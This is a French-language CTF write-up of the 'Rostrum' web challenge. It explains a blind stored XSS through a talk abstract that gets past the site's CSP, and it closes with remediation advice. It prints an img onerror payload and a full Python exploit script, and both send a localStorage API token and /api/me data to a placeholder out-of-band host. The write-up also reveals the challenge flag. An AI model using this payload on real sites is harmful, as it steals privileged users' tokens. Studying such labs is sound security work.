---
title: "Hack The Holidays CTF 2026 : Rostrum (Web, Stored XSS)"
description: "Une proposition de conférence piégée, lue par le comité de programme."
date: 2026-12-28 21:20:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, xss, stored-xss, csp]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / XSS stocké (analyse de CSP, exfiltration OOB) |
| **Difficulté** | Hard (350 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{ce1b10fad547b33dcb5ba6c479dbf9c6}` |
| **Résolu par** | **0xR3v3ng3r** |

---

### XSS stocké en aveugle contre un comité, lu au travers de la CSP

**Présentation.** Rostrum est un bureau d'appel à communications (call-for-papers) : un intervenant soumet une proposition de talk, puis le comité de programme relit toutes les propositions au même endroit. Ce schéma, « du contenu que je fournis sera lu plus tard par un humain ou bot privilégié », est le terrain de jeu classique du XSS stocké en aveugle, avec le comité comme victime.

**Reconnaissance.** On trouve le formulaire « Submit a talk » (`/submit`) : titre, intervenant, email, piste (track), abstract, bio. Les propositions sont visibles en aperçu public sur `/submissions`, et surtout relues par le comité dans un espace réservé. Le challenge fournit aussi un collaborateur hors-bande (Interact / OOB) : un petit serveur qui journalise toutes les requêtes reçues. Sa présence est un indice fort que la solution attendue exfiltre une donnée hors-bande (la victime, le comité, n'est pas moi, je dois donc capter ce que son navigateur envoie).

**Étudier la CSP.** Avant d'injecter, on lit la Content-Security-Policy du site, car elle dicte ce qui est exécutable :

![La CSP et ce qu'elle autorise](/assets/img/posts/hack-the-holidays-2026/rostrum/fig1_csp.png){: .shadow .rounded-10 }

- `script-src 'self'` sans `'unsafe-inline'` pour les balises, donc les `<script>` injectés sont bloqués ;
- mais les gestionnaires d'événements inline comme `onerror` sont autorisés (la directive ne contient pas `script-src-attr 'none'`) ;
- pas de `'unsafe-eval'`, donc `eval()` est interdit ;
- `img-src *`, donc on peut charger une image vers n'importe quel domaine, un canal d'exfiltration par image beacon.

Conclusion : un `<script>` ne passera pas, mais un `<img onerror="...">` avec du code inline (sans `eval`) oui, et on exfiltrera via `new Image().src = 'https://oob/...'`.

**La vulnérabilité : XSS stocké via l'abstract.** Le champ abstract est rendu sans assainissement dans la vue du comité. On y place donc :

```html
<img src=x onerror="
  var t=(localStorage.getItem('rostrum.apiToken')||'');
  new Image().src='https://OOB/ls?d=rostrum.apiToken='+encodeURIComponent(t);
  fetch('/api/me').then(r=>r.text()).then(d=>{ new Image().src='https://OOB/me?d='+encodeURIComponent(d); });
">
```

Que cherche-t-on ? En analysant le front du comité, l'app stocke un `rostrum.apiToken` dans le localStorage du comité, et c'est le flag. Le payload le lit et l'envoie par beacon vers notre collaborateur OOB.

**Déclenchement et capture du flag.** On soumet la proposition. Peu après, le bot comité ouvre la liste des propositions, le `onerror` s'exécute dans son navigateur, lit son `localStorage['rostrum.apiToken']` et déclenche la requête image vers notre OOB. On lit l'historique HTTP du collaborateur :

![Exfiltration OOB du apiToken](/assets/img/posts/hack-the-holidays-2026/rostrum/fig2_flag.png){: .shadow .rounded-10 }

```
GET /ls?d=rostrum.apiToken=WEBVERSE%7Bce1b10fad547b33dcb5ba6c479dbf9c6%7D
```

Une fois décodé (`%7B` vers `{`, `%7D` vers `}`), on obtient le flag.

**Flag :** `WEBVERSE{ce1b10fad547b33dcb5ba6c479dbf9c6}`

### Exploit final (script A vers Z)

`exploit.py` soumet une proposition dont l'abstract porte le payload `<img onerror=...>` qui exfiltre `rostrum.apiToken` vers un collaborateur OOB passé en argument.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com https://<mon-oob-host>
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Rostrum" (Hack The Holiday's 2026, HARD, 350 pts)
--------------------------------------------------------------------------
Bureau d'appel a communications (call-for-papers). Un speaker soumet une
proposition de talk ; le COMITE de programme (un bot) la relit dans son espace.
La CSP autorise les gestionnaires d'evenements inline (onerror) mais bloque
<script> et 'unsafe-eval'. img-src * -> exfiltration possible par image beacon.
=> XSS stocke en aveugle via l'abstract : <img onerror=...> lit /api/me
(rostrum.apiToken = le flag) + localStorage et l'envoie a un collaborateur
hors-bande (Interact). Le flag arrive dans l'historique HTTP du collaborateur.

Usage : python exploit.py https://<instance>...  https://<oob-host>
"""
import sys, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
OOB  = sys.argv[2].rstrip("/") if len(sys.argv) > 2 else "https://YOUR-OOB-HOST"

# Code inline (pas d'eval : la CSP interdit 'unsafe-eval'). Beacon image vers l'OOB.
JS = (
    "var t=(localStorage.getItem('rostrum.apiToken')||'');"
    "new Image().src='" + OOB + "/ls?d=rostrum.apiToken='+encodeURIComponent(t);"
    "fetch('/api/me').then(r=>r.text()).then(function(d){"
    "new Image().src='" + OOB + "/me?d='+encodeURIComponent(d);});"
)
ABSTRACT = '<img src=x onerror="' + JS + '">'

def main():
    s = requests.Session()
    # Soumission d'une proposition de talk ; l'abstract porte le payload XSS.
    data = {
        "title": "Zero-downtime migrations",
        "speaker": "Alex Researcher",
        "email": "alex@example.com",
        "track": "Platform and Infrastructure",
        "abstract": ABSTRACT,
        "bio": "Speaker",
    }
    r = s.post(BASE + "/submit", data=data, allow_redirects=True, timeout=20)
    print("[*] soumission :", r.status_code, "len", len(r.text))
    print("[*] Le comite (bot) va relire la proposition et declencher le onerror.")
    print("[*] Surveille l'historique HTTP de ton collaborateur OOB :")
    print("    GET " + OOB + "/ls?d=rostrum.apiToken=WEBVERSE{...}   <= le flag")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analyse

**Le chemin d'attaque de A à Z.** On soumet une proposition de talk dont le champ abstract contient une charge XSS `<img onerror=...>`. Le texte est stocké et réaffiché sans assainissement dans l'espace où le comité relit les propositions. Comme la CSP interdit les `<script>` mais autorise les gestionnaires inline, le `onerror` s'exécute dans le navigateur du comité ; il y lit le secret `rostrum.apiToken` du localStorage et l'exfiltre par un image beacon (`img-src *`) vers notre collaborateur hors-bande. Le flag apparaît dans l'historique HTTP de ce collaborateur.

**La logique derrière le challenge.** C'est un XSS stocké (CWE-79) dont la particularité est double. D'abord, la victime est un compte privilégié (le comité) : le XSS ne sert pas à voler une session lambda mais un secret applicatif (`apiToken`) accessible uniquement côté comité. Ensuite, le challenge force à lire finement la CSP : une CSP qui bloque `<script>` donne une fausse impression de protection, mais si elle oublie d'interdire les attributs d'événements inline (`script-src-attr` / `unsafe-hashes`) et laisse `img-src *`, elle laisse grande ouverte la voie `onerror` + beacon. Le collaborateur OOB matérialise le fait qu'en blind XSS, l'attaquant ne voit pas la page : il doit faire parler le navigateur de la victime vers un canal qu'il contrôle.

**Comment corriger les failles.** La correction première est l'assainissement/échappement du contenu : l'abstract (et tout champ libre) doit être échappé en HTML à l'affichage, ou passé par un sanitizer (DOMPurify) côté rendu, de sorte qu'un `<img onerror>` soit neutralisé. En défense en profondeur, durcir la CSP : ajouter `script-src-attr 'none'` (ou `base-uri 'none'` et pas d'`unsafe-inline`) pour bloquer les gestionnaires d'événements inline, et restreindre `img-src` / `connect-src` à des origines connues afin de couper les canaux d'exfiltration. Enfin, ne pas stocker de secret (`apiToken`) dans le localStorage, lisible par tout script de la page : un jeton d'API doit rester côté serveur ou dans un cookie `HttpOnly`, inaccessible au JavaScript, ce qui aurait rendu l'exfiltration sans objet.

---

*Challenge résolu par **0xR3v3ng3r***
